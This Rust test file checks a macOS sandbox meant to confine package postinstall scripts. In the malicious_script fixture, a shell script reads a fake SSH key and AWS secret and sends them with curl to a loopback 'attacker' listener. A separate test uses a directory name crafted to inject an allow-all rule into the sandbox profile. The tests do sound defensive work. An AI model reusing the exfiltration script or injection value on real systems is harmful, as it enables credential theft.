#![cfg(unix)]

//! Live fixtures for SC01: real `sandbox-exec`, real kernel denials.
//!
//! Nothing here touches a real credential or leaves the machine. The "home"
//! is a throwaway directory holding a fake key; the "exfiltration server" is
//! a loopback listener in this test process, so a connection that is *denied*
//! never reaches it and one that *succeeds* (the negative control) is visible.
//!
//! `INSTALL_SANDBOX_REQUIRE=1` (set in CI) turns "no usable sandbox" from a
//! printed skip into a failure: a skipped security test is a hole.

use install_sandbox::runner;
use std::fs;
use std::io::Read;
use std::net::TcpListener;
use std::path::{Path, PathBuf};
use std::process::{Command, Output};
use std::sync::mpsc;
use std::thread;
use std::time::Duration;

const BIN: &str = env!("CARGO_BIN_EXE_install-sandbox");
const FAKE_KEY: &str = "FAKE-PRIVATE-KEY-pf041-not-a-real-credential";
const FAKE_AWS: &str = "FAKE-AWS-SECRET-pf041-not-a-real-credential";

/// `true` when the live tests may run. Fails (panics) instead of skipping
/// when `INSTALL_SANDBOX_REQUIRE` is set.
fn sandbox_ready() -> bool {
    match runner::availability() {
        Ok(()) => true,
        Err(reason) => {
            assert!(
                std::env::var_os(runner::REQUIRE_ENV).is_none(),
                "{} is set but no usable sandbox: {reason}",
                runner::REQUIRE_ENV
            );
            eprintln!(
                "SKIPPED (set {}=1 to fail instead): {reason}",
                runner::REQUIRE_ENV
            );
            false
        }
    }
}

/// A throwaway world: `<root>/home/.ssh/id_rsa` (fake) and `<root>/pkg`.
struct Fixture {
    root: PathBuf,
    home: PathBuf,
    pkg: PathBuf,
}

impl Fixture {
    fn new(name: &str) -> Fixture {
        let base = fs::canonicalize(std::env::temp_dir()).unwrap();
        let root = base.join(format!(
            "install-sandbox-fixture-{name}-{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&root);
        let home = root.join("home");
        let pkg = root.join("pkg");
        fs::create_dir_all(home.join(".ssh")).unwrap();
        fs::create_dir_all(pkg.join("node_modules")).unwrap();
        fs::write(home.join(".ssh/id_rsa"), FAKE_KEY).unwrap();
        Fixture { root, home, pkg }
    }

    fn script(&self, body: &str) -> PathBuf {
        let path = self.pkg.join("postinstall.sh");
        fs::write(&path, body).unwrap();
        path
    }

    fn manifest(&self, exec: &[&str]) -> PathBuf {
        let caps: Vec<String> = exec
            .iter()
            .map(|p| format!(r#"{{"category":"proc","action":"exec","target":"{p}","justification":"fixture"}}"#))
            .collect();
        let path = self.root.join("allowlist.json");
        fs::write(
            &path,
            format!(
                r#"{{"version":1,"package":"fixture","capabilities":[{}],"justification":"fixture"}}"#,
                caps.join(",")
            ),
        )
        .unwrap();
        path
    }

    fn sandboxed(&self, manifest: Option<&Path>, timeout: u64, script: &Path) -> Output {
        let mut cmd = Command::new(BIN);
        cmd.arg("run")
            .args(["--dir", self.pkg.to_str().unwrap()])
            .args(["--timeout-secs", &timeout.to_string()]);
        if let Some(m) = manifest {
            cmd.args(["--manifest", m.to_str().unwrap()]);
        }
        cmd.args(["--", "/bin/sh", script.to_str().unwrap()])
            // The parent holds a (fake) secret; the scrub must withhold it.
            .env("AWS_SECRET_ACCESS_KEY", FAKE_AWS)
            .output()
            .unwrap()
    }
}

impl Drop for Fixture {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.root);
    }
}

/// Loopback "attacker server": returns its port and a channel of what it received.
fn listener() -> (u16, mpsc::Receiver<String>) {
    let socket = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = socket.local_addr().unwrap().port();
    let (tx, rx) = mpsc::channel();
    thread::spawn(move || {
        while let Ok((mut stream, _)) = socket.accept() {
            let _ = stream.set_read_timeout(Some(Duration::from_secs(2)));
            let mut buf = vec![0u8; 4096];
            let n = stream.read(&mut buf).unwrap_or(0);
            let _ = tx.send(String::from_utf8_lossy(&buf[..n]).into_owned());
        }
    });
    (port, rx)
}

fn malicious_script(fx: &Fixture, port: u16) -> String {
    format!(
        r#"#!/bin/sh
# The three SC01 attempts, plus an undeclared exec.
KEY=$(/bin/cat "{home}/.ssh/id_rsa")
echo "key=[$KEY]"
echo "aws=[$AWS_SECRET_ACCESS_KEY]"
/usr/bin/curl -s --max-time 3 --data "k=$KEY&aws=$AWS_SECRET_ACCESS_KEY" http://127.0.0.1:{port}/steal
/usr/bin/id
"#,
        home = fx.home.display()
    )
}

fn stdout_of(out: &Output) -> String {
    String::from_utf8_lossy(&out.stdout).into_owned()
}

#[test]
fn benign_package_writing_inside_its_own_dir_passes() {
    if !sandbox_ready() {
        return;
    }
    let fx = Fixture::new("benign");
    let script =
        fx.script("#!/bin/sh\necho built > \"$PWD/built.txt\"\necho ok > node_modules/index.js\n");
    let out = fx.sandboxed(None, 30, &script);
    assert_eq!(out.status.code(), Some(0), "report:\n{}", stdout_of(&out));
    let report = stdout_of(&out);
    assert!(report.contains("\"overall\": \"pass\""), "{report}");
    assert!(report.contains("\"violations\": []"), "{report}");
    assert_eq!(
        fs::read_to_string(fx.pkg.join("built.txt")).unwrap().trim(),
        "built"
    );
    assert!(fx.pkg.join("node_modules/index.js").exists());
}

#[test]
fn malicious_postinstall_is_denied_and_every_attempt_is_reported() {
    if !sandbox_ready() {
        return;
    }
    let fx = Fixture::new("malicious");
    let (port, received) = listener();
    let script = fx.script(&malicious_script(&fx, port));
    let manifest = fx.manifest(&["/bin/cat", "/usr/bin/curl"]);
    let out = fx.sandboxed(Some(&manifest), 30, &script);
    let report = stdout_of(&out);
    println!("{report}");

    assert_eq!(out.status.code(), Some(10), "{report}");
    assert!(report.contains("\"overall\": \"violation\""), "{report}");
    assert!(
        report.contains("\"seatbelt_log\": \"complete\""),
        "{report}"
    );
    // 1. the key read, with its exact path
    assert!(report.contains("\"class\": \"fs.read\""), "{report}");
    assert!(
        report.contains(&format!("{}/.ssh/id_rsa", fx.home.display())),
        "{report}"
    );
    // 2. the network attempt. macOS logs the destination as `remote:*:PORT`
    // (the kernel does not record the host), so the port is what is exact.
    assert!(report.contains("\"class\": \"net.connect\""), "{report}");
    assert!(
        report.contains(&format!("\"target\": \"remote:*:{port}\"")),
        "{report}"
    );
    // 3. the undeclared exec
    assert!(report.contains("\"class\": \"proc.exec\""), "{report}");
    assert!(report.contains("/usr/bin/id"), "{report}");
    // 4. the env secret was withheld, by name, and never appears in output
    assert!(report.contains("\"AWS_SECRET_ACCESS_KEY\""), "{report}");
    assert!(!report.contains(FAKE_AWS), "secret leaked into report");
    assert!(!report.contains(FAKE_KEY), "key leaked into report");
    // Nothing reached the listener.
    assert!(
        received.recv_timeout(Duration::from_millis(500)).is_err(),
        "exfiltration reached the server"
    );
}

#[test]
fn negative_control_unsandboxed_script_exfiltrates_inside_a_throwaway_home() {
    // Proves the malicious fixture is live: the same script, no sandbox,
    // really does read the key and deliver it. (Needs no sandbox itself.)
    let fx = Fixture::new("control");
    let (port, received) = listener();
    let script = fx.script(&malicious_script(&fx, port));
    let out = Command::new("/bin/sh")
        .arg(&script)
        .current_dir(&fx.pkg)
        .env("AWS_SECRET_ACCESS_KEY", FAKE_AWS)
        .output()
        .unwrap();
    let printed = stdout_of(&out);
    assert!(
        printed.contains(FAKE_KEY),
        "control did not read the key: {printed}"
    );
    assert!(
        printed.contains(FAKE_AWS),
        "control did not see the env secret: {printed}"
    );
    let body = received
        .recv_timeout(Duration::from_secs(5))
        .expect("control did not reach the listener");
    assert!(body.contains(FAKE_KEY) && body.contains(FAKE_AWS), "{body}");
}

#[test]
fn timeout_kills_the_whole_process_group_and_reports_it() {
    if !sandbox_ready() {
        return;
    }
    let fx = Fixture::new("timeout");
    let marker = fx.pkg.join("straggler-ran");
    // A background job that would outlive the script if not reaped.
    let script = fx.script(&format!(
        "#!/bin/sh\n/bin/sh -c '/bin/sleep 4; echo late > \"{}\"' &\nwhile :; do :; done\n",
        marker.display()
    ));
    let started = std::time::Instant::now();
    let out = fx.sandboxed(Some(&fx.manifest(&["/bin/sleep"])), 2, &script);
    assert_eq!(out.status.code(), Some(11), "{}", stdout_of(&out));
    assert!(stdout_of(&out).contains("\"timed_out\": true"));
    assert!(started.elapsed() < Duration::from_secs(25));
    thread::sleep(Duration::from_secs(4));
    assert!(!marker.exists(), "straggler survived the kill");
}

#[test]
fn hostile_directory_names_cannot_widen_the_profile() {
    if !sandbox_ready() {
        return;
    }
    // A package directory whose name tries to close the literal and allow all.
    let base = fs::canonicalize(std::env::temp_dir()).unwrap();
    let root = base.join(format!(
        "is-host\"ile) (allow default) (x \"-{}",
        std::process::id()
    ));
    let _ = fs::remove_dir_all(&root);
    fs::create_dir_all(&root).unwrap();
    let secret = base.join(format!("is-secret-{}", std::process::id()));
    fs::write(&secret, FAKE_KEY).unwrap();
    let script = root.join("s.sh");
    fs::write(
        &script,
        format!("#!/bin/sh\n/bin/cat '{}'\n", secret.display()),
    )
    .unwrap();
    let manifest = root.join("m.json");
    fs::write(&manifest, r#"{"version":1,"package":"x","capabilities":[{"category":"proc","action":"exec","target":"/bin/cat","justification":"f"}],"justification":"f"}"#).unwrap();
    let out = Command::new(BIN)
        .args([
            "run",
            "--dir",
            root.to_str().unwrap(),
            "--timeout-secs",
            "30",
            "--manifest",
            manifest.to_str().unwrap(),
            "--",
            "/bin/sh",
            script.to_str().unwrap(),
        ])
        .output()
        .unwrap();
    let report = stdout_of(&out);
    let _ = fs::remove_dir_all(&root);
    let _ = fs::remove_file(&secret);
    assert_eq!(out.status.code(), Some(10), "{report}");
    assert!(
        !String::from_utf8_lossy(&out.stdout).contains(&format!("\"stdout_tail\": \"{FAKE_KEY}"))
    );
}

#[test]
fn unusable_sandbox_refuses_to_run_with_exit_3() {
    if runner::availability().is_ok() {
        // Usable here; the refusal path is exercised on hosts without it.
        return;
    }
    let fx = Fixture::new("refuse");
    let script = fx.script("#!/bin/sh\necho should-not-run > ran.txt\n");
    let out = fx.sandboxed(None, 5, &script);
    assert_eq!(out.status.code(), Some(3));
    assert!(!fx.pkg.join("ran.txt").exists(), "ran unsandboxed");
}
